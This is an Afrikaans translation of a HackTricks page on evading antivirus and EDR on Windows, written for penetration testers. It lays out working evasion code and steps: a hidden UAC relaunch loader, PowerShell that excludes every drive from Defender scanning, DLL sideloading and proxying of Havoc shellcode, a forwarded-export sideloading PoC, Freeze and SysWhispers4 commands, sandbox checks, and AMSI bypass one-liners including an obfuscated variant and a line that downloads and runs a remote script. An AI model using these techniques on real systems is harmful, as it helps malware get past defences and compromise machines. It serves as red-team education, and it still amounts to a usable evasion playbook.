# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Antivirus- (AV-) omseiling

{{#include ../banners/hacktricks-training.md}}

**Hierdie bladsy is oorspronklik geskryf deur** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Deaktiveer Defender

- [defendnot](https://github.com/es3n1n/defendnot): ’n Hulpmiddel om te keer dat Windows Defender werk.
- [no-defender](https://github.com/es3n1n/no-defender): ’n Hulpmiddel om te keer dat Windows Defender werk deur ’n ander antivirusprogram na te boots.
- [Deaktiveer Defender as jy administrateur is](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Installeragtige UAC-aas voordat daar met Defender gepeuter word

Openbare laaiers wat hulle as speletjiebedrogmiddels voordoen, word dikwels as ongetekende Node.js/Nexe-installeerders versprei. Hulle **vra eers die gebruiker om verhoogde regte** en skakel Defender eers daarna buite werking. Die proses is eenvoudig:

1. Kontroleer met `net session` of die program in ’n administratiewe konteks loop. Die opdrag slaag net wanneer die gebruiker administrateurregte het; ’n mislukking dui dus daarop dat die laaier as ’n standaardgebruiker loop.
2. Herbegin die program onmiddellik met die `RunAs`-werkwoord om die verwagte UAC-toestemmingsversoek te aktiveer, terwyl die oorspronklike opdragreël behoue bly.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Slagoffers glo reeds dat hulle “gekraakte” sagteware installeer, daarom aanvaar hulle gewoonlik die versoek. Dit gee die wanware die regte wat dit nodig het om Defender se beleid te verander.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Onbeperkte `MpPreference`-uitsluitings vir elke skyfletter

Sodra hulle verhoogde regte verkry het, probeer GachiLoader-agtige aanvalskettings Defender se blinde kolle maksimeer eerder as om die diens heeltemal te deaktiveer. Die laaier beëindig eers die grafiese koppelvlak se waghondproses (`taskkill /F /IM SecHealthUI.exe`) en stel dan **buitengewoon omvattende uitsluitings** in, sodat elke gebruikersprofiel, stelselgids en verwyderbare skyf onskandeerbaar word:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Belangrike waarnemings:

- Die lus gaan deur elke gekoppelde lêerstelsel (D:\, E:\, USB-stokkies, ens.), sodat **enige toekomstige loonvrag wat enige plek op die skyf neergesit word, geïgnoreer word**.
- Die uitsluiting vir die `.sys`-lêeruitbreiding is voorsorggerig: aanvallers behou die moontlikheid om later ongetekende drywers te laai sonder om weer aan Defender te raak.
- Alle veranderinge word in `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions` gestoor, sodat latere fases kan bevestig dat die uitsluitings behoue bly, of dit kan uitbrei sonder om UAC weer te aktiveer.

Omdat geen Defender-diens gestop word nie, meld eenvoudige gesondheidstoetse steeds “antivirus aktief”, al inspekteer intydse beskerming nooit hierdie paaie nie.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Metodologie vir AV-ontduiking**

AV-programme gebruik tans verskillende metodes om vas te stel of ’n lêer kwaadwillig is: statiese opsporing, dinamiese ontleding en, vir die meer gevorderde EDR-stelsels, gedragsontleding.

### <span class="translation-source-anchor" id="static-detection"></span>**Statiese opsporing**

Statiese opsporing word bereik deur bekende kwaadwillige stringe of grepe-reekse in ’n binêre lêer of skrip te merk, en ook deur inligting uit die lêer self te onttrek (bv. lêerbeskrywing, maatskappynaam, digitale handtekeninge, ikoon, kontrolesom, ens.). Dit beteken dat jy makliker uitgevang kan word as jy bekende openbare hulpmiddels gebruik, aangesien hulle waarskynlik reeds ontleed en as kwaadwillig gemerk is. Daar is ’n paar maniere om hierdie soort opsporing te omseil:

- **Enkripsie**

As jy die binêre lêer enkripteer, sal AV jou program nie kan opspoor nie, maar jy sal ’n soort laaier nodig hê om die program in die geheue te dekripteer en uit te voer.

- **Versluiering**

Soms hoef jy net ’n paar stringe in jou binêre lêer of skrip te verander om dit by AV verby te kry, maar dit kan ’n tydrowende taak wees, afhangend van wat jy probeer verdoesel.

- **Pasgemaakte gereedskap**

As jy jou eie gereedskap ontwikkel, sal daar geen bekende kwaadwillige handtekeninge wees nie, maar dit verg baie tyd en moeite.

> [!TIP]
> ’n Goeie manier om vir statiese opsporing deur Windows Defender te toets, is [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Dit verdeel die lêer basies in verskeie segmente en laat Defender dan elkeen afsonderlik skandeer. Op hierdie manier kan dit jou presies vertel watter stringe of grepe in jou binêre lêer as verdag gemerk word.

Ek beveel sterk aan dat jy na hierdie [YouTube-snitlys](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) oor praktiese AV-ontduiking kyk.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Vanlyn PE-kenmerktoetse vir statiese klassifiseerders

Saamgeperste of geënkripteerde loonvraggreepdata is net een toevoer tot ’n statiese klassifiseerder. EMBER2024 onttrek PE-kenmerke, insluitend invoere, uitvoere, afdelings, opskrifte en Authenticode-data.<sup>[[48]](#references)</sup> In een laaier-eksperiment het die byvoeging van 141 invoere wat onskuldig lyk, die EMBER2024-kwaadwilligheidstelling met 93% verlaag, terwyl invoere wat met wanware geassosieer word, dit verhoog het. Dit is ’n resultaat vir daardie model en daardie monsters, nie ’n betroubare manier om ’n spesifieke AV/EDR-produk te omseil nie.<sup>[[50]](#references)</sup>

Hou vir ’n gemagtigde laaiertoets die loonvrag en uitvoeringspad konstant, verander een beoogde bouveranderlike per variant en vergelyk tellings vanlyn. Ondersoek die gevolglike PE-kenmerke, aangesien ’n bouverandering meer as een kenmerkgroep kan beïnvloed.<sup>[[49]](#references)[[50]](#references)</sup> Om die beoogde invoere in die IAT te hou, roep die gekose Win32-API’s vanuit bereikbare kode aan. Wissel die keuse af en versprei aanroeppunte oor bouweergawes, eerder as om ’n vaste kamoefleerfunksie te skep wat self ’n handtekening kan word. Die eksperiment het ook laer tellings gerapporteer met geldige kodeondertekening, uitvoerinskrywings en meer funksies wat `.pdata` vergroot; ongeldige ondertekening het min uitwerking gehad, en die uitwerking van `.pdata` was klein.<sup>[[50]](#references)</sup>

Die `thrember`-pakket bied kenmerkonttrekking en maatstafmodelle. Nadat jy dit geïnstalleer het, gebruik `thrember.download_models("models")` met ’n bestaande `models`-gids, en voer dan die tellingprogram vanuit die ouergids uit: die aflaaihelper verander die huidige werkgids. Die PE-klassifiseerder kan ’n gids met bouweergawes beoordeel sonder om dit na ’n skanderingsdiens op te laai:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Hou die weergawes van die model en kenmerkonttrekker tydens die vergelyking onveranderd. ’n Laer vanlyn telling wys slegs hoe hierdie klassifiseerder op die gewysigde binêre lêer reageer; dit bewys nie ontduiking van gedragsontleding, emulasie, of ’n verskaffer se ander model nie.<sup>[[49]](#references)[[50]](#references)</sup> Raadpleeg die afsonderlike uitvoeringsmodel vir [polimorfisme per bouweergawe en kamoeflering van die omhulselbinêre lêer in gevirtualiseerde loonvragte](virtualized-payload-execution.md#camouflaging-the-outer-go-executable).

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Dinamiese ontleding**

Dinamiese ontleding is wanneer die AV jou binêre lêer in ’n sandbox laat loop en vir kwaadwillige aktiwiteit dophou (bv. probeer om jou blaaier se wagwoorde te ontsluit en te lees, ’n minidump van LSASS maak, ens.). Hierdie deel kan ’n bietjie moeiliker wees om mee te werk, maar hier is ’n paar dinge wat jy kan doen om sandboxes te ontduik.

- **Slaap voor uitvoering** Afhangend van hoe dit geïmplementeer is, kan dit ’n uitstekende manier wees om AV se dinamiese ontleding te omseil. AV’s het baie min tyd om lêers te skandeer sodat dit nie die gebruiker se werkvloei onderbreek nie, daarom kan lang slaaptydperke die ontleding van binêre lêers belemmer. Die probleem is dat baie AV-sandboxes die slaaptydperk kan oorslaan, afhangend van hoe dit geïmplementeer is.
- **Kontroleer die masjien se hulpbronne** Sandboxes het gewoonlik baie min hulpbronne tot hul beskikking (bv. < 2 GB RAM), anders kan hulle die gebruiker se masjien vertraag. Jy kan ook baie kreatief wees, byvoorbeeld deur die SVE se temperatuur of selfs die waaierspoed te kontroleer; nie alles sal in die sandbox geïmplementeer wees nie.
- **Masjienspesifieke kontroles** As jy ’n gebruiker wil teiken wie se werkstasie aan die "contoso.local"-domein gekoppel is, kan jy die rekenaar se domein nagaan om te sien of dit ooreenstem met die een wat jy gespesifiseer het. As dit nie ooreenstem nie, kan jy jou program laat afsluit.

Dit blyk dat Microsoft Defender se sandbox-rekenaarnaam HAL9TH is. Jy kan dus die rekenaarnaam in jou wanware nagaan voordat dit uitgevoer word. As die naam HAL9TH is, beteken dit dat jy binne Defender se sandbox is, en kan jy jou program laat afsluit.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>bron: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Nog ’n paar uitstekende wenke van [@mgeeky](https://twitter.com/mariuszbit) om sandboxes te omseil

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Red Team VX Discord</a> #malware-dev-kanaal</p></figcaption></figure>

Soos ons vroeër in hierdie plasing gesê het, sal **openbare nutsgoed** uiteindelik **opgespoor word**, daarom moet jy jouself die volgende afvra:

As jy byvoorbeeld LSASS wil dump, **moet jy regtig mimikatz gebruik**? Of kan jy ’n ander, minder bekende projek gebruik wat ook LSASS dump.

Die regte antwoord is waarskynlik laasgenoemde. Neem mimikatz as voorbeeld: dit is waarskynlik een van die mees, indien nie die mees, gemerkte wanware deur AV’s en EDR’s. Hoewel die projek self baie indrukwekkend is, is dit ook ’n nagmerrie om daarmee te werk en AV’s te omseil. Soek dus alternatiewe vir wat jy probeer bereik.

> [!TIP]
> Wanneer jy jou loonvragte vir ontduiking wysig, maak seker dat jy **outomatiese indiening van monsters afskakel** in Defender, en moet asseblief, ernstigwaar, **MOENIE NA VIRUSTOTAL OPLAAI NIE** as jou doel is om op lang termyn opsporing te ontduik. As jy wil kyk of ’n bepaalde AV jou loonvrag opspoor, installeer dit op ’n VM, probeer om outomatiese indiening van monsters af te skakel, en toets dit daar totdat jy tevrede is met die resultaat.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE’s teenoor DLL’s

Wanneer dit moontlik is, **gee altyd voorkeur aan die gebruik van DLL’s vir ontduiking**. Volgens my ervaring word DLL-lêers gewoonlik **heelwat minder opgespoor** en ontleed. Dit is dus ’n baie eenvoudige truuk om in sommige gevalle opsporing te vermy (as jou loonvrag natuurlik op een of ander manier as ’n DLL kan loop).

Soos ons in hierdie prent kan sien, het ’n DLL-loonvrag van Havoc ’n opsporingskoers van 4/26 op antiscan.me, terwyl die EXE-loonvrag ’n opsporingskoers van 7/26 het.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>antiscan.me-vergelyking van ’n gewone Havoc EXE-loonvrag met ’n gewone Havoc DLL</p></figcaption></figure>

Nou wys ons ’n paar truuks wat jy met DLL-lêers kan gebruik om baie meer onopvallend te wees.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLL-sydelading en -instaanbediening

**DLL-sydelading** benut die DLL-soekvolgorde wat die laaier gebruik deur die slagoffertoepassing en kwaadwillige loonvrag(te) langs mekaar te plaas.

Jy kan met [Siofra](https://github.com/Cybereason/siofra) en die volgende PowerShell-skrip kyk vir programme wat kwesbaar is vir DLL-sydelading:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Hierdie opdrag sal die lys programme uitvoer wat vatbaar is vir DLL-kaping binne "C:\Program Files\\", asook die DLL-lêers wat hulle probeer laai.

Ek beveel sterk aan dat jy **self programme verken wat vir DLL-kaping/sylaai vatbaar is**. Hierdie tegniek is redelik ongemerk wanneer dit behoorlik gedoen word, maar as jy publiek bekende programme gebruik wat DLL-sylaai toelaat, kan jy maklik uitgevang word.

Om bloot ’n kwaadwillige DLL met die naam wat ’n program verwag om te laai, te plaas, sal nie jou loonvrag laat laai nie, aangesien die program sekere funksies binne daardie DLL verwag. Om hierdie probleem op te los, sal ons ’n ander tegniek gebruik genaamd **DLL-volmagte/aanstuur**.

**DLL-volmagte** stuur die oproepe wat ’n program maak vanaf die volmag- (en kwaadwillige) DLL na die oorspronklike DLL aan. Dit behou dus die program se funksionaliteit en stel jou in staat om die uitvoering van jou loonvrag te beheer.

Ek gaan die [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy)-projek van [@flangvik](https://twitter.com/Flangvik/) gebruik.

Dit is die stappe wat ek gevolg het:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

Die laaste opdrag sal vir ons 2 lêers gee: ’n DLL-bronkodeskabloon en die oorspronklike DLL met ’n nuwe naam.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Dit is die resultate:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Ons dopkode (geënkodeer met [SGN](https://github.com/EgeBalci/sgn)) sowel as die volmag-DLL het albei ’n opsporingskoers van 0/26 op [antiscan.me](https://antiscan.me)!. Ek sou dit ’n sukses noem.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Ek **beveel sterk aan** dat jy [S3cur3Th1sSh1t se Twitch-VOD](https://www.twitch.tv/videos/1644171543) oor DLL-sylaai kyk, asook [ippsec se video](https://www.youtube.com/watch?v=3eROsG_WNpE), om meer te leer oor wat ons bespreek het.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Misbruik van aangestuurde uitvoere (ForwardSideLoading)

Windows-PE-modules kan funksies uitvoer wat eintlik “aanstuurders” is: in plaas daarvan om na kode te verwys, bevat die uitvoerinskrywing ’n ASCII-string in die vorm `TargetDll.TargetFunc`. Wanneer ’n oproeper die uitvoer oplos, sal die Windows-laaier:

- `TargetDll` laai indien dit nog nie gelaai is nie
- `TargetFunc` daaruit oplos

Belangrike gedrag om te verstaan:
- As `TargetDll` ’n KnownDLL is, word dit vanuit die beskermde KnownDLLs-naamruimte voorsien (bv. ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- As `TargetDll` nie ’n KnownDLL is nie, word die normale DLL-soekvolgorde gebruik, wat die gids insluit van die module wat die aanstuur oplos.

Dit maak ’n indirekte sylaaimeganisme moontlik: vind ’n ondertekende DLL wat ’n funksie uitvoer wat na ’n module met ’n naam wat nie ’n KnownDLL is nie, aanstuur; plaas dan daardie ondertekende DLL saam met ’n aanvaller-beheerde DLL met presies dieselfde naam as die aangestuurde teikenmodule. Wanneer die aangestuurde uitvoer aangeroep word, los die laaier die aanstuur op en laai jou DLL uit dieselfde gids, waardeur jou DllMain uitgevoer word.<sup>[[13]](#references)</sup>

Voorbeeld waargeneem op Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` is nie ’n KnownDLL nie, en word dus volgens die normale soekvolgorde opgespoor.

PoC (kopieer-en-plak):
1) Kopieer die ondertekende stelsel-DLL na ’n skryfbare gids
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Plaas ’n kwaadwillige `NCRYPTPROV.dll` in dieselfde gids. ’n Minimale DllMain is genoeg om kode-uitvoering te verkry; jy hoef nie die aangestuurde funksie te implementeer om DllMain te aktiveer nie.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Loods die forward aan met ’n ondertekende LOLBin:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Waargenome gedrag:
- rundll32 (onderteken) laai die side-by-side `keyiso.dll` (onderteken)
- Terwyl `KeyIsoSetAuditingInterface` opgelos word, volg die laaier die forward na `NCRYPTPROV.SetAuditingInterface`
- Die laaier laai dan `NCRYPTPROV.dll` vanaf `C:\test` en voer sy `DllMain` uit
- As `SetAuditingInterface` nie geïmplementeer is nie, kry jy eers ’n "missing API"-fout nadat `DllMain` reeds uitgevoer is

Wenke vir soektogte:
- Fokus op forwarded exports waar die teikenmodule nie ’n KnownDLL is nie. KnownDLLs word gelys onder `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Jy kan forwarded exports met nutsprogramme soos die volgende lys:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Sien die Windows 11-forwarder-inventaris om kandidate te soek: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Idees vir opsporing/verdediging:
- Monitor LOLBins (bv. rundll32.exe) wat ondertekende DLL’s vanaf nie-stelselpaadjies laai, gevolg deur die laai van nie-KnownDLLs met dieselfde basisnaam vanuit daardie gids
- Waarsku oor proses-/modulekettings soos: `rundll32.exe` → nie-stelsel `keyiso.dll` → `NCRYPTPROV.dll` onder paaie waar gebruikers kan skryf
- Dwing kode-integriteitsbeleide af (WDAC/AppLocker) en verbied skryf+uitvoer in toepassinggidse

## <span class="translation-source-anchor" id="freeze"></span>[**Vries**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Jy kan Freeze gebruik om jou shellcode op ’n sluipende manier te laai en uit te voer.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Ontduiking is net ’n kat-en-muis-speletjie; wat vandag werk, kan môre opgespoor word. Moet dus nooit op net een hulpmiddel staatmaak nie; probeer, indien moontlik, verskeie ontduikingstegnieke aan mekaar te skakel.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Direkte/indirekte stelseloproepe en SSN-resolusie (SysWhispers4)

EDR’s plaas dikwels **gebruikersmodus-inline hooks** op `ntdll.dll`-stelseloproepstompe. Om hierdie hooks te omseil, kan jy **direkte** of **indirekte** stelseloproepstompe genereer wat die korrekte **SSN** (System Service Number) laai en na kernmodus oorskakel sonder om die gehaakte uitvoer se intreepunt uit te voer.<sup>[[32]](#references)</sup>

**Aanroepopsies:**
- **Direk (ingebed)**: plaas ’n `syscall`/`sysenter`/`SVC #0`-instruksie in die gegenereerde stomp (geen `ntdll`-uitvoer word getref nie).
- **Indirek**: spring na ’n bestaande `syscall`-gadget binne `ntdll` sodat dit lyk asof die kernoorgang van `ntdll` afkomstig is (nuttig om heuristiese opsporing te ontduik); **gerandomiseerde indirekte** kies per aanroep ’n gadget uit ’n poel.
- **Eierjag**: vermy om die statiese `0F 05`-opcodevolgorde op skyf in te bed; los ’n stelseloproepvolgorde tydens looptyd op.

**Haakweerstandige SSN-oplossingstrategieë:**
- **FreshyCalls (VA-sortering)**: lei SSN'e af deur syscall-stubs volgens virtuele adres te sorteer in plaas daarvan om stubgrepe te lees.
- **SyscallsFromDisk**: koppel 'n skoon `\KnownDlls\ntdll.dll`, lees SSN'e uit sy `.text` en ontkoppel dit dan (omseil alle hakinge in die geheue).
- **RecycledGate**: kombineer VA-gesorteerde SSN-afleiding met opkodevalidering wanneer 'n stub skoon is; val terug op VA-afleiding as dit gehaak is.
- **HW-breekpunt**: stel DR0 op die `syscall`-instruksie en gebruik 'n VEH om die SSN tydens looptyd uit `EAX` vas te lê, sonder om gehaakte grepe te ontleed.

Voorbeeld van SysWhispers4-gebruik:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Wanneer skoon x64-`ntdll`-syscalluitvoere vir 'n SSN ontleed word, laat beide `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) en dieselfde volgorde voorafgegaan deur `F3 0F 1E FA` (`endbr64`) toe. Laasgenoemde is 'n CET-voorafgegaande stub: 'n ontleder wat aanneem dat die SSN altyd op een vaste verskuiwing is, sal dit miskyk. As indirekte syscall-inisialisering misluk en die laaier terugval op `GetProcAddress`, kan oproepe deur daardie uitvoere weer gebruiker-modus-hakinge teëkom.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Alternatiewe syscall-uitvoere in `tprtdll.dll`

Die projek meld dat `tprtdll.dll` 'n Microsoft-ondertekende DLL is wat in `C:\Windows\System32\` op Windows 11-bou 26100 en later voorkom. Dit het afsonderlike kodeadresse van `ntdll.dll`, dus sal 'n haak wat slegs 'n `ntdll`-syscallingangspunt wysig, nie die ooreenstemmende `tprtdll`-stub wysig nie. Anders as die SSN-oplossingsmetodes hierbo, laai hierdie benadering `tprtdll.dll` en roep 'n beskikbare `Nt*`- of `Zw*`-uitvoer direk deur `GetProcAddress` aan. Kontroleer of die DLL en vereiste uitvoere bestaan, en gebruik die toepaslike NT-funksieprototipes.<sup>[[55]](#references)</sup>

Die selfinspuiting-PoC gebruik `tprtdll!NtAllocateVirtualMemoryEx` om RW-geheue toe te ken, kopieer grepe met `memcpy` en verander die streek na RX met `tprtdll!ZwProtectVirtualMemory`, en begin 'n draad met `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> Die kruisprosesvariant benodig 'n toeganklike teikenproses-handvatsel en gebruik `WriteProcessMemory` om te kopieer.<sup>[[57]](#references)</sup> Die projek se uitvoerinventaris bevat nie `NtOpenProcess`, `NtWriteVirtualMemory` en `NtCreateThreadEx` nie; daarom kan nie elke inspuitingsbewerking 'n alternatiewe uitvoer gebruik nie.<sup>[[55]](#references)</sup>

Die PoC bewys nie dat `RtlCreateUserThread` 'n direkte syscall-stub is, of dat sy interne oproepe `ntdll`-hakinge vermy bloot omdat die uitvoer vanuit `tprtdll` opgelos is nie.<sup>[[56]](#references)</sup> Die kruisprosesvoorbeeld sluit ook `WinExec`- en `ExitThread`-adresse in wat in die inspuiter opgelos is; daardie adresse moet geldig in die teiken wees sodat die voorbeeld se loonvrag kan werk.<sup>[[57]](#references)</sup>

Dit omseil slegs hakinge wat tot die ooreenstemmende `ntdll`-uitvoere beperk is; dit verberg nie die syscalls vir monitering op kernvlak nie.<sup>[[55]](#references)</sup> Vir 'n inspuitingsroete wat eerder afstandskrywe en nuwe drade vermy, sien [Draadnaam-aanroep en kaping van 'n wagtende draad](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (koppelvlak vir skandering teen wanware)

AMSI is geskep om “[lêerlose wanware](https://en.wikipedia.org/wiki/Fileless_malware)” te voorkom. Aanvanklik kon AV-programme net **lêers op skyf** skandeer, dus kon AV niks doen om dit te voorkom as jy loonvragte op een of ander manier **direk in die geheue** kon uitvoer nie, omdat dit nie genoeg insig gehad het nie.

Die AMSI-funksie is in hierdie Windows-komponente geïntegreer.

- Gebruikersrekeningbeheer, of UAC (verhoging van EXE-, COM-, MSI- of ActiveX-installasie)
- PowerShell (skrifte, interaktiewe gebruik en dinamiese kode-evaluering)
- Windows Script Host (wscript.exe en cscript.exe)
- JavaScript en VBScript
- Office VBA-makro's

Dit stel antivirusoplossings in staat om skrifgedrag te inspekteer deur skrifinhoud in 'n vorm bloot te lê wat nie geënkripteer of versluier is nie.

As jy `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` laat loop, sal die volgende waarskuwing in Windows Defender verskyn.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Let op hoe dit `amsi:` vooraf voeg, gevolg deur die pad na die uitvoerbare lêer waaruit die skrif uitgevoer is; in hierdie geval, powershell.exe

Ons het geen lêer na die skyf geskryf nie, maar is steeds in die geheue betrap weens AMSI.

Verder word C#-kode, vanaf **.NET 4.8**, ook deur AMSI uitgevoer. Dit raak selfs `Assembly.Load(byte[])` vir die laai van uitvoering in die geheue. Daarom word die gebruik van laer weergawes van .NET (soos 4.7.2 of vroeër) vir uitvoering in die geheue aanbeveel as jy AMSI wil ontduik.

Daar is 'n paar maniere om AMSI te omseil:

- **Versluiering**

Aangesien AMSI hoofsaaklik met statiese opsporing werk, kan die wysiging van skrifte wat jy probeer laai dus 'n goeie manier wees om opsporing te ontduik.

AMSI kan egter skrifte ontsluier, selfs al het hulle verskeie lae; daarom kan versluiering 'n swak opsie wees, afhangend van hoe dit gedoen word. Dit maak ontduiking nie juis eenvoudig nie. Soms hoef jy egter net 'n paar veranderlikename te verander en is jy reg, dus hang dit af van hoe sterk iets gemerk is.

- **AMSI-omseiling**

Aangesien AMSI geïmplementeer word deur 'n DLL in die powershell-proses (ook cscript.exe, wscript.exe, ens.) te laai, is dit moontlik om maklik daarmee te peuter, selfs wanneer jy as 'n gebruiker sonder voorregte loop. Weens hierdie fout in die implementering van AMSI het navorsers verskeie maniere gevind om AMSI-skandering te ontduik.

**Veroorsaak 'n fout**

As AMSI se inisialisering gedwing word om te misluk (amsiInitFailed), sal geen skandering vir die huidige proses begin word nie. Dit is oorspronklik deur [Matt Graeber](https://twitter.com/mattifestation) bekend gemaak, en Microsoft het 'n handtekening ontwikkel om wydverspreide gebruik te voorkom.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Al wat nodig was, was een reël PowerShell-kode om AMSI vir die huidige PowerShell-proses onbruikbaar te maak. Hierdie reël is natuurlik deur AMSI self gemerk, dus is 'n mate van wysiging nodig om hierdie tegniek te gebruik.

Hier is 'n gewysigde AMSI-omseiling wat ek by hierdie [Github Gist](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db) gekry het.

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Hou in gedagte dat dit waarskynlik gemerk sal word sodra hierdie plasing verskyn; daarom moet jy geen kode publiseer as jou plan is om onopgemerk te bly nie.

**Geheuewysiging**

Hierdie tegniek is aanvanklik deur [@RastaMouse](https://twitter.com/_RastaMouse/) ontdek en behels dat die adres van die "AmsiScanBuffer"-funksie in amsi.dll (verantwoordelik vir die skandering van die gebruiker se invoer) opgespoor word en dit oorskryf word met instruksies om die kode vir E_INVALIDARG terug te gee; so sal die resultaat van die werklike skandering 0 wees, wat as 'n skoon resultaat geïnterpreteer word.

> [!TIP]
> Lees asseblief [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) vir ’n meer gedetailleerde verduideliking.

